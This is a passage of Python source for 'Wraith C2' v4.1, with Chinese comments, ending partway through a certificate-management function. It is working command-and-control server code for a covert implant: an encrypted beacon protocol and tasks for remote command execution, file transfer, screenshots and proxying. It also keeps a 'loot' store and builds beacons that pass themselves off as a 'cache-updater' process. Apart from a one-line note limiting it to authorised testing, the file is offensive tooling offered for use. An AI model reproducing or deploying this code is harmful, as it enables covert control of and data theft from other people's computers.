#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
3c_server.py — Wraith C2 服务端（参数化版 v4.1）
=================================================
协议: HTTP(S) + ChaCha20-Poly1305 AEAD + HKDF-SHA256
消息: hex_type\\nkey=val\\nkey=val\\n\\n

相对旧版的变化
-------------
1. 监听 IP / 端口 / token / SNI / 盐 全部可从 config.json、命令行或 Web 控制台指定
2. 新增「参数中心」：服务端参数 + beacon 编译参数，一处配置两端共用
3. 新增证书管理：一键签发自签证书（SAN 含 IP）、激活、下载
4. 新增一键构建：按参数生成 gcc argv，编译 3c_4.0.c 产出 beacon 并可下载
5. 盐（KDF salt）支持显式指定，服务端不再依赖 hostname 猜谜（旧猜测保留为兼容开关）

⚠️ 仅限授权安全测试 / 安全研究 / 红蓝对抗教学。

用法:
  python3 3c_server.py                      # 读 config.json（无则默认 0.0.0.0:8080）
  python3 3c_server.py --host 10.0.0.5 --port 443 --tls --cert cert.pem --key key.pem
  python3 3c_server.py --ask-bind           # 交互输入监听 IP/端口
  python3 3c_server.py --salt lab-2026-x    # 指定 KDF 盐（与 beacon -DSALT_HOST 一致）
"""

import argparse
import base64
import copy
import csv
import hashlib
import hmac
import ipaddress
import json
import os
import re
import shutil
import socket
import ssl
import struct
import subprocess
import sys
import threading
import time
import uuid
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from io import StringIO
from urllib.parse import parse_qs, urlparse

VERSION = "4.1"
BASE = os.path.dirname(os.path.abspath(__file__))
LOOT_DIR = os.path.join(BASE, "loot")
CERT_DIR = os.path.join(BASE, "certs")
BUILD_DIR = os.path.join(BASE, "builds")
CONFIG_PATH = os.path.join(BASE, "config.json")
AUDIT_PATH = os.path.join(BASE, "audit.log")
WEBUI_DIR = os.path.join(BASE, "webui")
MAX_BODY = 8 * 1024 * 1024

# =============================================================================
# ChaCha20-Poly1305 AEAD (RFC 8439) — 纯 Python，与 3c_4.0.c 对应
# =============================================================================

def _rotl32(v, c):
    return ((v << c) | (v >> (32 - c))) & 0xFFFFFFFF


def _r32le(s):
    return s[0] | (s[1] << 8) | (s[2] << 16) | (s[3] << 24)


def _w32le(v):
    return bytes([v & 0xFF, (v >> 8) & 0xFF, (v >> 16) & 0xFF, (v >> 24) & 0xFF])


def _qr(x, a, b, c, d):
    x[a] = (x[a] + x[b]) & 0xFFFFFFFF; x[d] ^= x[a]; x[d] = _rotl32(x[d], 16)
    x[c] = (x[c] + x[d]) & 0xFFFFFFFF; x[b] ^= x[c]; x[b] = _rotl32(x[b], 12)
    x[a] = (x[a] + x[b]) & 0xFFFFFFFF; x[d] ^= x[a]; x[d] = _rotl32(x[d], 8)
    x[c] = (x[c] + x[d]) & 0xFFFFFFFF; x[b] ^= x[c]; x[b] = _rotl32(x[b], 7)


class ChaCha20:
    """ChaCha20 流密码（IETF 12 字节 nonce）"""

    def __init__(self, key, nonce, counter=0):
        self.s = [0] * 16
        self.s[0] = 0x61707865; self.s[1] = 0x3320646e
        self.s[2] = 0x79622d32; self.s[3] = 0x6b206574
        self.s[4] = _r32le(key[0:4]); self.s[5] = _r32le(key[4:8])
        self.s[6] = _r32le(key[8:12]); self.s[7] = _r32le(key[12:16])
        self.s[8] = _r32le(key[16:20]); self.s[9] = _r32le(key[20:24])
        self.s[10] = _r32le(key[24:28]); self.s[11] = _r32le(key[28:32])
        self.s[12] = counter
        self.s[13] = _r32le(nonce[0:4]); self.s[14] = _r32le(nonce[4:8])
        self.s[15] = _r32le(nonce[8:12])
        self.pos = 64
        self.blk = bytearray(64)

    def _block(self):
        x = [a for a in self.s]
        for _ in range(10):
            _qr(x, 0, 4, 8, 12)
            _qr(x, 1, 5, 9, 13)
            _qr(x, 2, 6, 10, 14)
            _qr(x, 3, 7, 11, 15)
            _qr(x, 0, 5, 10, 15)
            _qr(x, 1, 6, 11, 12)
            _qr(x, 2, 7, 8, 13)
            _qr(x, 3, 4, 9, 14)
        for i in range(16):
            v = (x[i] + self.s[i]) & 0xFFFFFFFF
            self.blk[i * 4:(i + 1) * 4] = _w32le(v)
        self.s[12] = (self.s[12] + 1) & 0xFFFFFFFF
        self.pos = 0

    def xor(self, data):
        out = bytearray(len(data))
        for i in range(len(data)):
            if self.pos >= 64:
                self._block()
            out[i] = data[i] ^ self.blk[self.pos]
            self.pos += 1
        return bytes(out)


def poly1305_mac(key, msg):
    """Poly1305 MAC — RFC 8439"""
    rb = bytearray(key[0:16])
    rb[3] &= 15; rb[7] &= 15; rb[11] &= 15; rb[15] &= 15
    rb[4] &= 252; rb[8] &= 252; rb[12] &= 252
    r = int.from_bytes(bytes(rb), 'little')
    s = int.from_bytes(key[16:32], 'little')
    p = (1 << 130) - 5
    h = 0
    i = 0
    while i < len(msg):
        chunk = msg[i:i + 16]
        n = int.from_bytes(chunk + b'\x01', 'little')
        h = ((h + n) * r) % p
        i += 16
    return ((h + s) % (1 << 128)).to_bytes(16, 'little')


CC_NONCE = 12
POLY_TAG = 16
AAD_STR = b"c2/v3"


def aead_encrypt(key, nonce, aad, plaintext):
    cc0 = ChaCha20(key, nonce, 0)
    poly_key = cc0.xor(bytes(64))[:32]

    cc1 = ChaCha20(key, nonce, 1)
    ciphertext = cc1.xor(plaintext)

    mac_input = bytearray()
    mac_input += aad
    while len(mac_input) % 16 != 0:
        mac_input.append(0)
    mac_input += ciphertext
    while len(mac_input) % 16 != 0:
        mac_input.append(0)
    mac_input += struct.pack('<Q', len(aad))
    mac_input += struct.pack('<Q', len(plaintext))

    tag = poly1305_mac(poly_key, bytes(mac_input))
    return ciphertext, tag


def aead_decrypt(key, nonce, aad, ciphertext, tag):
    cc0 = ChaCha20(key, nonce, 0)
    poly_key = cc0.xor(bytes(64))[:32]

    mac_input = bytearray()
    mac_input += aad
    while len(mac_input) % 16 != 0:
        mac_input.append(0)
    mac_input += ciphertext
    while len(mac_input) % 16 != 0:
        mac_input.append(0)
    mac_input += struct.pack('<Q', len(aad))
    mac_input += struct.pack('<Q', len(ciphertext))

    expected_tag = poly1305_mac(poly_key, bytes(mac_input))
    if not hmac.compare_digest(tag, expected_tag):
        return None

    cc1 = ChaCha20(key, nonce, 1)
    return cc1.xor(ciphertext)


# =============================================================================
# HKDF 变体 + Base64 URL-safe（与 3c_4.0.c 对应）
# =============================================================================

def derive_key(token, salt):
    """prk = HMAC-SHA256(salt, token); ok = HMAC(prk, 0x01); return ok XOR prk"""
    prk = hmac.new(salt, token.encode(), hashlib.sha256).digest()
    ok = hmac.new(prk, b'\x01', hashlib.sha256).digest()
    return bytes(a ^ b for a, b in zip(ok, prk))


def kdf_salt(salt_text, sni):
    """KDF 盐 = SHA256(salt ‖ sni)，与客户端 _sh_up 两段拼接口径一致"""
    return hashlib.sha256((salt_text + sni).encode()).digest()


def kdf_fp(salt_text, sni):
    return kdf_salt(salt_text, sni).hex()[:8]


B64_TABLE = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_"


def b64enc(data):
    n = len(data)
    o = []
    for i in range(0, n, 3):
        v = (data[i] << 16)
        if i + 1 < n:
            v |= data[i + 1] << 8
        if i + 2 < n:
            v |= data[i + 2]
        o.append(B64_TABLE[(v >> 18) & 0x3F])
        o.append(B64_TABLE[(v >> 12) & 0x3F])
        o.append(B64_TABLE[(v >> 6) & 0x3F] if i + 1 < n else '=')
        o.append(B64_TABLE[v & 0x3F] if i + 2 < n else '=')
    return ''.join(o)


def b64dec(s):
    s = s.rstrip('\r\n').rstrip('=')
    dt = {c: i for i, c in enumerate(B64_TABLE)}
    dt['='] = 0
    out = bytearray()
    for i in range(0, len(s), 4):
        v = 0
        valid = 0
        for j in range(4):
            if i + j >= len(s):
                break
            c = s[i + j]
            if c in ('=', '\r', '\n'):
                break
            if c in dt:
                v = (v << 6) | dt[c]
                valid += 1
        if valid >= 4:
            out.append((v >> 16) & 0xFF)
            out.append((v >> 8) & 0xFF)
            out.append(v & 0xFF)
        elif valid == 3:
            out.append((v >> 10) & 0xFF)
            out.append((v >> 2) & 0xFF)
        elif valid == 2:
            out.append((v >> 4) & 0xFF)
    return bytes(out)


# =============================================================================
# 协议消息
# =============================================================================

MSG_NOOP = 0x00
MSG_EXEC = 0x10
MSG_RESULT = 0x11
MSG_SLEEP = 0x30
MSG_FILE_DL = 0x40
MSG_FILE_UL = 0x41
MSG_FILE_DAT = 0x42
MSG_SCREEN = 0x50
MSG_PROXY = 0x60
MSG_MODULE = 0x70
MSG_EXIT = 0xFF

MSG_NAMES = {
    MSG_NOOP: "noop", MSG_EXEC: "exec", MSG_RESULT: "result", MSG_SLEEP: "sleep",
    MSG_FILE_DL: "download", MSG_FILE_UL: "upload", MSG_FILE_DAT: "filedata",
    MSG_SCREEN: "screenshot", MSG_PROXY: "proxy", MSG_MODULE: "module", MSG_EXIT: "exit",
}


def pack_msg(msg_type, kvs=None):
    parts = [f"{msg_type:02X}"]
    if kvs:
        for k, v in kvs.items():
            parts.append(f"{k}={v}")
    return ('\n'.join(parts) + '\n\n').encode()


def parse_msg(data):
    try:
        text = data.decode('latin-1')
        lines = text.split('\n')
        if len(lines) < 2:
            return None
        msg_type = int(lines[0], 16)
        kvs = {}
        for line in lines[1:]:
            if '=' in line:
                k, v = line.split('=', 1)
                kvs[k] = v
        return msg_type, kvs
    except Exception:
        return None


# =============================================================================
# 参数注册表 — 单一真相源（schema / 校验 / argv 生成都读它）
# =============================================================================

TOKEN_RE = re.compile(r"^[A-Za-z0-9_\-]+$")          # 不限长度（协议本身也不限）
ADMIN_RE = re.compile(r"^[A-Za-z0-9_\-]{8,64}$")     # 管理令牌仍要求 >=8
TOKEN_MAX = 4096                                     # 工程上限：避免 argv/宏过长编译失败
SALT_RE = re.compile(r"^[A-Za-z0-9._:\-]{8,64}$")
HOSTNAME_RE = re.compile(r"^[A-Za-z0-9._\-]{1,64}$")
HOST_RE = re.compile(r"^[A-Za-z0-9]([A-Za-z0-9._\-]{0,251})$")
PIN_RE = re.compile(r"^[0-9A-Fa-f]{64}$")
PROC_RE = re.compile(r"^[A-Za-z0-9._\-]{1,15}$")
OUTNAME_RE = re.compile(r"^[A-Za-z0-9._\-]{1,64}$")
PATHS_OK = ("/api/v1/stream", "/api/v1/events")

EXEC_SPEC = [
    ("exec_deadline_ms", "EXEC_DEADLINE_MS", 15000, 1000, 600000),
    ("exec_reap_ms", "EXEC_REAP_MS", 2000, 100, 60000),
    ("exec_out_max", "EXEC_OUT_MAX", 262144, 4096, 16777216),
    ("exec_mem_max", "EXEC_MEM_MAX", 524288, 4096, 67108864),
    ("exec_rq_mem_max", "EXEC_RQ_MEM_MAX", 16777216, 1048576, 268435456),
    ("exec_max_concurrent", "EXEC_MAX_CONCURRENT", 2, 1, 8),
    ("exec_cmd_max", "EXEC_CMD_MAX", 4096, 64, 65536),
    ("exec_poll_ms", "EXEC_POLL_MS", 100, 10, 1000),
    ("exec_io_chunk", "EXEC_IO_CHUNK", 4096, 512, 65536),
    ("exec_child_as_mb", "EXEC_CHILD_AS_MB", 256, 16, 4096),
    ("exec_child_cpu_sec", "EXEC_CHILD_CPU_SEC", 15, 1, 300),
]

PARAM_SPEC = [
    # key, group, label, type, default, affect, 附加
    dict(key="server.bind_ip", group="server", label="监听 IP", type="anyip",
         default="0.0.0.0", affect="rebind", hint="0.0.0.0=全部网卡"),
    dict(key="server.port", group="server", label="监听端口", type="int",
         default=8080, min=1, max=65535, affect="rebind"),
    dict(key="server.token", group="server", label="Token", type="secret",
         default="", pattern=TOKEN_RE, max_len=TOKEN_MAX,
         msg="只允许 [A-Za-z0-9_-]，长度不限（<=4096）", secret=True,
         hint="长度不限；建议 16 位以上，短口令只是更弱，不影响可用"),
    dict(key="server.sni", group="server", label="SNI", type="host",
         default="127.0.0.1", hint="KDF 盐的第二段"),
    dict(key="server.salt", group="server", label="会话盐", type="secret",
         default="", pattern=SALT_RE, msg="8-64 位 [A-Za-z0-9._:-]", secret=True),
    dict(key="server.legacy_guess", group="server", label="兼容旧 hostname 盐", type="bool", default=True),
    dict(key="server.expected_hostname", group="server", label="旧盐 hostname", type="str",
         default="", pattern=HOSTNAME_RE, msg="1-64 位 [A-Za-z0-9._-]"),
    dict(key="server.tls", group="server", label="启用 TLS", type="bool", default=False, affect="rebind"),
    dict(key="server.cert", group="server", label="证书路径", type="path",
         default="cert.pem", affect="rebind"),
    dict(key="server.key", group="server", label="私钥路径", type="path",
         default="key.pem", affect="rebind"),
    dict(key="server.admin_token", group="server", label="管理令牌", type="secret",
         default="", pattern=ADMIN_RE, msg="8-64 位 [A-Za-z0-9_-]（管理接口用，不能太短）",
         secret=True, affect="hot"),
    dict(key="server.trust_proxy", group="server", label="信任反代头", type="bool", default=False,
         hint="仅在 nginx 后面时开启，用 X-Real-IP 判定来源"),

    dict(key="beacon.front_host", group="beacon", label="目标 IP/域名", type="host", default=""),
    dict(key="beacon.sni_host", group="beacon", label="SNI", type="host", default=""),
    dict(key="beacon.front_path", group="beacon", label="C2 路径", type="enum",
         default="/api/v1/stream", choices=list(PATHS_OK)),
    dict(key="beacon.c2_port", group="beacon", label="端口", type="int",
         default=0, min=0, max=65535, hint="0=跟随服务端端口"),
    dict(key="beacon.tls", group="beacon", label="beacon 走 TLS", type="tristate", default=None),
    dict(key="beacon.token", group="beacon", label="Token", type="secret",
         default="", pattern=TOKEN_RE, max_len=TOKEN_MAX,
         msg="只允许 [A-Za-z0-9_-]，长度不限（<=4096）", secret=True,
         hint="空=跟随服务端；必须与 server.token 完全一致"),
    dict(key="beacon.salt", group="beacon", label="会话盐", type="secret",
         default="", pattern=SALT_RE, msg="8-64 位", secret=True, hint="空=跟随服务端"),
    dict(key="beacon.cert_pin", group="beacon", label="证书指纹", type="str",
         default="", pattern=PIN_RE, msg="空或 64 位 hex"),
    dict(key="beacon.proc_mask", group="beacon", label="进程名", type="str",
         default="cache-updater", pattern=PROC_RE, msg="1-15 位，禁方括号"),
    dict(key="beacon.lp_min", group="beacon", label="心跳下限(秒)", type="int", default=45, min=5, max=3600),
    dict(key="beacon.lp_max", group="beacon", label="心跳上限(秒)", type="int", default=180, min=5, max=3600),
    dict(key="beacon.debug", group="beacon", label="调试日志(危险)", type="bool", default=False),
]
for _k, _m, _d, _lo, _hi in EXEC_SPEC:
    PARAM_SPEC.append(dict(key="beacon.exec." + _k.replace("exec_", ""),
                           group="beacon.exec", label=_m.replace("EXEC_", "").lower(),
                           type="int", default=_d, min=_lo, max=_hi, macro=_m))

SPEC_BY_KEY = {p["key"]: p for p in PARAM_SPEC}


def dig(data, path):
    cur = data
    for part in path.split("."):
        if not isinstance(cur, dict):
            return None
        cur = cur.get(part)
    return cur


def setdig(data, path, value):
    parts = path.split(".")
    cur = data
    for part in parts[:-1]:
        if not isinstance(cur.get(part), dict):
            cur[part] = {}
        cur = cur[part]
    cur[parts[-1]] = value


def deep_merge(dst, patch):
    for k, v in (patch or {}).items():
        if isinstance(v, dict) and isinstance(dst.get(k), dict):
            deep_merge(dst[k], v)
        else:
            dst[k] = v
    return dst


DEFAULTS = {
    "server": {
        "bind_ip": "0.0.0.0", "port": 8080, "token": "", "sni": "127.0.0.1",
        "salt": "", "legacy_guess": True, "expected_hostname": "",
        "tls": False, "cert": "cert.pem", "key": "key.pem", "admin_token": "",
        "trust_proxy": False,
    },
    "beacon": {
        "front_host": "", "sni_host": "", "front_path": "/api/v1/stream",
        "c2_port": 0, "tls": None, "token": "", "salt": "", "cert_pin": "",
        "proc_mask": "cache-updater", "lp_min": 45, "lp_max": 180, "debug": False,
        "exec": {k.replace("exec_", ""): d for k, _m, d, _lo, _hi in EXEC_SPEC},
    },
    "build": {"src": "3c_4.0.c", "gcc": "gcc", "timeout": 120, "keep": 20},
}


def validate_value(spec, value):
    t = spec["type"]
    if t == "bool":
        if not isinstance(value, bool):
            return "必须是 true/false"
        return None
    if t == "tristate":
        if value is not None and not isinstance(value, bool):
            return "必须是 true/false/null"
        return None
    if t == "int":
        if isinstance(value, bool) or not isinstance(value, int):
            return "必须是整数"
        if "min" in spec and value < spec["min"]:
            return f"不能小于 {spec['min']}"
        if "max" in spec and value > spec["max"]:
            return f"不能大于 {spec['max']}"
        return None
    if t == "anyip":
        try:
            ipaddress.ip_address(str(value))
        except ValueError:
            return "不是合法 IP"
        return None
    if t in ("host",):
        s = str(value or "")
        if not s:
            return None
        try:
            ipaddress.ip_address(s)
            return None
        except ValueError:
            pass
        if not HOST_RE.fullmatch(s):
            return "不是合法 IP/域名"
        return None
    if t == "enum":
        if value not in spec.get("choices", []):
            return "取值必须是 " + " / ".join(spec.get("choices", []))
        return None
    if t == "path":
        s = str(value or "")
        if not s or s.startswith(("/", "\\")) or ".." in s:
            return "必须是脚本目录内的相对路径"
        return None
    if t == "secret":
        s = str(value or "")
        if s == "":
            return None
        if not spec["pattern"].fullmatch(s):
            return spec.get("msg", "格式不正确")
        if spec.get("max_len") and len(s) > spec["max_len"]:
            return "不能超过 %d 个字符" % spec["max_len"]
        return None
    if t == "str":
        s = str(value or "")
        if s == "" and spec.get("default", "") != "":
            return "不能为空"
        if "pattern" in spec and s and not spec["pattern"].fullmatch(s):
            return spec.get("msg", "格式不正确")
        return None
    return None


def validate_all(data):
    errs = []
    for spec in PARAM_SPEC:
        v = dig(data, spec["key"])
        msg = validate_value(spec, v)
        if msg:
            errs.append({"field": spec["key"], "msg": msg})
    lp_min = dig(data, "beacon.lp_min")
    lp_max = dig(data, "beacon.lp_max")
    if isinstance(lp_min, int) and isinstance(lp_max, int) and lp_max <= lp_min:
        errs.append({"field": "beacon.lp_max", "msg": "必须大于心跳下限"})
    return errs


def resolve_beacon(cfg):
    """把 beacon 参数按「跟随服务端」规则展开，返回 (params, errors)"""
    b = copy.deepcopy(cfg.get("beacon") or {})
    s = cfg.get("server") or {}
    bind_ip = s.get("bind_ip") or "0.0.0.0"

    if not b.get("front_host") and bind_ip not in ("0.0.0.0", "::", ""):
        b["front_host"] = bind_ip
    if not b.get("sni_host"):
        b["sni_host"] = b.get("front_host") or s.get("sni")
    if not b.get("c2_port"):
        b["c2_port"] = int(s.get("port") or 8080)
    if b.get("tls") is None:
        b["tls"] = bool(s.get("tls"))
    if not b.get("token"):
        b["token"] = s.get("token") or os.environ.get("C2_TOKEN") or "default-token"
    if not b.get("salt"):
        b["salt"] = s.get("salt") or ""

    execd = b.get("exec") or {}
    for k, macro, dflt, lo, hi in EXEC_SPEC:
        short = k.replace("exec_", "")
        execd[short] = int(execd.get(short, dflt))
    b["exec"] = execd

    errs = []
    for spec in PARAM_SPEC:
        if not spec["key"].startswith("beacon."):
            continue
        key = spec["key"][len("beacon."):]
        if key.startswith("exec."):
            short = key[5:]
            val = execd.get(short)
            if not isinstance(val, int) or val < 0:
                errs.append({"field": spec["key"], "msg": "必须是正整数"})
            continue
        msg = validate_value(spec, b.get(key))
        if msg:
            errs.append({"field": spec["key"], "msg": msg})
    if not b.get("front_host"):
        errs.append({"field": "beacon.front_host", "msg": "不能为空（服务端监听 0.0.0.0 时必须填目标 IP）"})
    return b, errs


def beacon_inconsistency(cfg, b):
    """检查构建参数与服务端是否对齐（不对齐的产物注定 403）"""
    s = cfg.get("server") or {}
    out = []
    s_sni = s.get("sni") or ""
    s_token = s.get("token") or os.environ.get("C2_TOKEN") or "default-token"
    s_salt = s.get("salt") or ""
    if (b.get("sni_host") or "") != s_sni:
        out.append({"field": "beacon.sni_host", "msg": f"与 server.sni={s_sni} 不一致，产物将无法注册"})
    if (b.get("token") or "") != s_token:
        out.append({"field": "beacon.token", "msg": "与 server.token 不一致，产物将无法注册"})
    if (b.get("salt") or "") != s_salt:
        out.append({"field": "beacon.salt", "msg": "与 server.salt 不一致，产物将无法注册"})
    return out


def build_argv(b, src, out):
    """按固定顺序生成 gcc argv（shell=False，值全部白名单校验过）"""
    a = []
    if os.name != "nt" and shutil.which("nice"):
        a += ["nice", "-n", "10"]
    a += ["gcc", "-std=gnu99", "-O2", "-s", "-Wall",
          "-fno-stack-protector", "-fomit-frame-pointer"]
    a += [
        '-DFRONT_HOST="%s"' % b["front_host"],
        '-DSNI_HOST="%s"' % b["sni_host"],
        '-DFRONT_PATH="%s"' % b["front_path"],
        "-DC2_PORT=%d" % int(b["c2_port"]),
    ]
    if b.get("token"):
        a += ['-DAUTH_TOKEN="%s"' % b["token"], '-DKEY_SEED="%s"' % b["token"]]
    if b.get("salt"):
        a.append('-DSALT_HOST="%s"' % b["salt"])
    if b.get("tls") is False:
        a.append("-DNO_TLS")
    if b.get("cert_pin"):
        a.append('-DCERT_PIN="%s"' % b["cert_pin"])
    if b.get("proc_mask") and b["proc_mask"] != "cache-updater":
        a.append('-DPROC_MASK="%s"' % b["proc_mask"])
    if int(b.get("lp_min", 45)) != 45:
        a.append("-DLP_MIN=%d" % int(b["lp_min"]))
    if int(b.get("lp_max", 180)) != 180:
        a.append("-DLP_MAX=%d" % int(b["lp_max"]))
    if b.get("debug"):
        a.append("-DDEBUG")
    for k, macro, dflt, lo, hi in EXEC_SPEC:
        short = k.replace("exec_", "")
        v = int((b.get("exec") or {}).get(short, dflt))
        if v != dflt:
            a.append("-D%s=%d" % (macro, v))
    a += ["-o", out, src, "-ldl"]
    return a


# =============================================================================
# 配置存储
# =============================================================================

class Config:
    def __init__(self, path=CONFIG_PATH):
        self.path = path
        self.data = copy.deepcopy(DEFAULTS)
        self.lock = threading.RLock()
        self.loaded = False

    def load(self):
        try:
            with open(self.path, encoding="utf-8") as f:
                raw = json.load(f)
            if not isinstance(raw, dict):
                raise ValueError("config root must be object")
            if isinstance(raw.get("server"), dict):
                raw["server"].pop("auth_user", None)
                raw["server"].pop("auth_pass", None)
            merged = copy.deepcopy(DEFAULTS)
            deep_merge(merged, raw)
            self.data = merged
            self.loaded = True
        except FileNotFoundError:
            self.loaded = False
        except (OSError, ValueError) as e:
            print(f"[warn] 读取 {self.path} 失败（{e}），使用默认值", file=sys.stderr)
        return self.loaded

    def save(self):
        tmp = self.path + ".tmp"
        with self.lock:
            data = copy.deepcopy(self.data)
        with open(tmp, "w", encoding="utf-8") as f:
            json.dump(data, f, ensure_ascii=False, indent=2)
        try:
            os.chmod(tmp, 0o600)
        except OSError:
            pass
        os.replace(tmp, self.path)

    def get(self, path, default=None):
        v = dig(self.data, path)
        return default if v is None else v

    def set(self, path, value):
        with self.lock:
            setdig(self.data, path, value)


def audit(action, detail, ip=""):
    rec = {"ts": time.strftime("%Y-%m-%dT%H:%M:%S"), "ip": ip, "action": action, "detail": detail}
    try:
        with open(AUDIT_PATH, "a", encoding="utf-8") as f:
            f.write(json.dumps(rec, ensure_ascii=False) + "\n")
    except OSError:
        pass


# =============================================================================
# 服务器上下文
# =============================================================================

class Ctx:
    def __init__(self, cfg):
        self.cfg = cfg
        self.agents = AgentManager()
        self.loot = LootManager(LOOT_DIR)
        self.certs = CertManager(CERT_DIR)
        self.builds = BuildManager(BUILD_DIR, self)
        self.ctl = None
        self.stats = {"decrypt_fail": 0, "last_fail_ip": "", "last_fail_ts": 0, "recent": []}
        self.stats_lock = threading.Lock()

    @property
    def token(self):
        return self.cfg.get("server.token") or os.environ.get("C2_TOKEN") or "default-token"

    @property
    def sni(self):
        return self.cfg.get("server.sni") or ""

    @property
    def salt(self):
        return self.cfg.get("server.salt") or ""

    def fp(self):
        return kdf_fp(self.salt, self.sni) if self.salt else ""

    def note_fail(self, ip):
        with self.stats_lock:
            self.stats["decrypt_fail"] += 1
            self.stats["last_fail_ip"] = ip
            self.stats["last_fail_ts"] = time.time()
            self.stats["recent"] = ([f"{time.strftime('%H:%M:%S')} {ip}"] + self.stats["recent"])[:10]


# =============================================================================
# Agent / 任务 / 结果
# =============================================================================

class Agent:
    def __init__(self, agent_id, remote_ip, hostname, os_name, arch, session_key):
        self.agent_id = agent_id
        self.remote_ip = remote_ip
        self.hostname = hostname
        self.os_name = os_name
        self.arch = arch
        self.session_key = session_key
        self.last_seen = time.time()
        self.first_seen = time.time()
        self.online = True
        self.notes = ""
        self.tasks = []
        self.result_kinds = []
        self.results = []
        self.lp_interval = 45
        self.pending_result_kind = "result"
        self.pending_result_path = None

    def to_dict(self):
        return {
            "id": self.agent_id, "hostname": self.hostname, "os": self.os_name,
            "arch": self.arch, "ip": self.remote_ip, "online": self.online,
            "last_seen": time.strftime("%H:%M:%S", time.localtime(self.last_seen)),
            "last_seen_ts": self.last_seen, "first_seen_ts": self.first_seen,
            "lp": self.lp_interval, "pending_tasks": len(self.tasks),
            "pending_kind": self.pending_result_kind, "results": len(self.results),
            "notes": self.notes,
        }


class AgentManager:
    def __init__(self):
        self.agents = {}
        self.lock = threading.Lock()

    def get_or_create(self, agent_id, remote_ip, session_key, metadata=None):
        meta = metadata or {}
        with self.lock:
            a = self.agents.get(agent_id)
            if a:
                a.last_seen = time.time()
                a.online = True
                a.remote_ip = remote_ip
                a.session_key = session_key
                if meta.get("host"):
                    a.hostname = meta["host"]
                return a, False
            a = Agent(agent_id, remote_ip,
                      meta.get("host") or "unknown",
                      meta.get("os") or "Linux",
                      meta.get("arch") or "x86_64",
                      session_key)
            self.agents[agent_id] = a
        notify(f"[+] NEW AGENT: {agent_id[:12]}... {a.hostname} ({a.os_name}/{a.arch}) from {remote_ip}")
        return a, True

    def add_task(self, agent_id, task_type, kvs=None, result_kind="result", result_path=None):
        with self.lock:
            a = self.agents.get(agent_id)
            if not a:
                return False
            a.tasks.append((task_type, kvs or {}))
            a.result_kinds.append(result_kind)
            a.pending_result_kind = result_kind
            a.pending_result_path = result_path
            return True

    def pop_task(self, agent_id):
        with self.lock:
            a = self.agents.get(agent_id)
            if a and a.tasks:
                kind = a.result_kinds.pop(0) if a.result_kinds else "result"
                return a.tasks.pop(0), kind
        return None, None

    def clear_tasks(self, agent_id):
        with self.lock:
            a = self.agents.get(agent_id)
            if not a:
                return 0
            n = len(a.tasks)
            a.tasks.clear()
            a.result_kinds.clear()
            return n

    def remove(self, agent_id):
        with self.lock:
            return self.agents.pop(agent_id, None) is not None

    def add_result(self, agent_id, result):
        with self.lock:
            a = self.agents.get(agent_id)
            if a:
                a.results.append(result)
                if len(a.results) > 1000:
                    del a.results[:len(a.results) - 1000]

    def list(self):
        with self.lock:
            return list(self.agents.items())

    def get(self, agent_id):
        with self.lock:
            return self.agents.get(agent_id)

    def offline_check(self, timeout=180):
        now = time.time()
        with self.lock:
            for a in self.agents.values():
                if a.online and (now - a.last_seen) > timeout:
                    a.online = False


# =============================================================================
# Loot（下载 / 截屏）
# =============================================================================

class LootManager:
    def __init__(self, base_dir):
        self.base_dir = base_dir
        self.index = []
        self.lock = threading.Lock()
        for sub in ("downloads", "screenshots"):
            os.makedirs(os.path.join(base_dir, sub), exist_ok=True)
        self._load_index()

    def _load_index(self):
        try:
            with open(os.path.join(self.base_dir, "index.json"), encoding="utf-8") as f:
                self.index = json.load(f)
            if not isinstance(self.index, list):
                self.index = []
        except (OSError, ValueError):
            self.index = []

    def _save_index(self):
        p = os.path.join(self.base_dir, "index.json")
        tmp = p + ".tmp"
        try:
            with open(tmp, "w", encoding="utf-8") as f:
                json.dump(self.index, f, ensure_ascii=False)
            os.replace(tmp, p)
        except OSError:
            pass

    def add(self, kind, name, data, agent_id, hostname):
        ext = ""
        if kind == "screenshot" and not (name or "").lower().endswith((".png", ".jpg", ".jpeg")):
            ext = ".png"
        safe = re.sub(r"[^A-Za-z0-9._-]", "_", os.path.basename(name or "unknown"))
        stamp = time.strftime("%Y%m%d_%H%M%S")
        sha = hashlib.sha256(data).hexdigest()[:12]
        item_id = f"{kind[0]}-{stamp}-{sha}"
        fname = f"{item_id}_{safe}{ext}" if safe else f"{item_id}{ext}"
        relpath = os.path.join("downloads" if kind == "download" else "screenshots", fname)
        with open(os.path.join(self.base_dir, relpath), "wb") as f:
            f.write(data)
        entry = {"id": item_id, "kind": kind, "name": name, "size": len(data),
                 "agent_id": agent_id, "hostname": hostname, "time": time.time(),
                 "sha256": sha, "relpath": relpath}
        with self.lock:
            self.index.insert(0, entry)
            self.index = self.index[:500]
            self._save_index()
        return entry

    def list(self, agent_id=None):
        with self.lock:
            items = [dict(e) for e in self.index]
        if agent_id:
            items = [e for e in items if e["agent_id"] == agent_id]
        return items

    def get(self, item_id):
        with self.lock:
            for e in self.index:
                if e["id"] == item_id:
                    return dict(e)
        return None

    def remove(self, item_id):
        ent = self.get(item_id)
        if not ent:
            return False
        try:
            os.remove(os.path.join(self.base_dir, ent["relpath"]))
        except OSError:
            pass
        with self.lock:
            self.index = [e for e in self.index if e["id"] != item_id]
            self._save_index()
        return True


# =============================================================================
# 证书管理
# =============================================================================

class CertManager:
    def __init__(self, base_dir):
        self.base_dir = base_dir
        os.makedirs(base_dir, exist_ok=True)
        self.lock = threading.Lock()

    def _meta_path(self, cid):
        return os.path.join(self.base_dir, cid, "meta.json")

    def list(self):
        out = []
        for name in sorted(os.listdir(self.base_dir), reverse=True):
            p = self._meta_path(name)
            if not os.path.exists(p):
                continue
            try:
                with open(p, encoding="utf-8") as f:
                    out.append(json.load(f))
            except (OSError, ValueError):
                continue
        return out

    def get(self, cid):
        for e in self.list():
            if e.get("id") == cid:
                return e
        return None

    def create(self, ip, cn="", days=365, bits=2048):
        try:
            ipa = ipaddress.ip_address(str(ip))
        except ValueError:
            raise ValueError("不是合法 IP")
        if bits not in (2048, 3072, 4096):
            raise ValueError("位数只允许 2048/3072/4096")
        days = int(days)
        if not (1 <= days <= 3650):
            raise ValueError("有效期需在 1-3650 天")
        cn = (cn or str(ipa)).strip()
        if not re.fullmatch(r"[A-Za-z0-9._:\-]{1,64}", cn):
            raise ValueError("CN 只允许 [A-Za-z0-9._:-]，最长 64")
        if not shutil.which("openssl"):
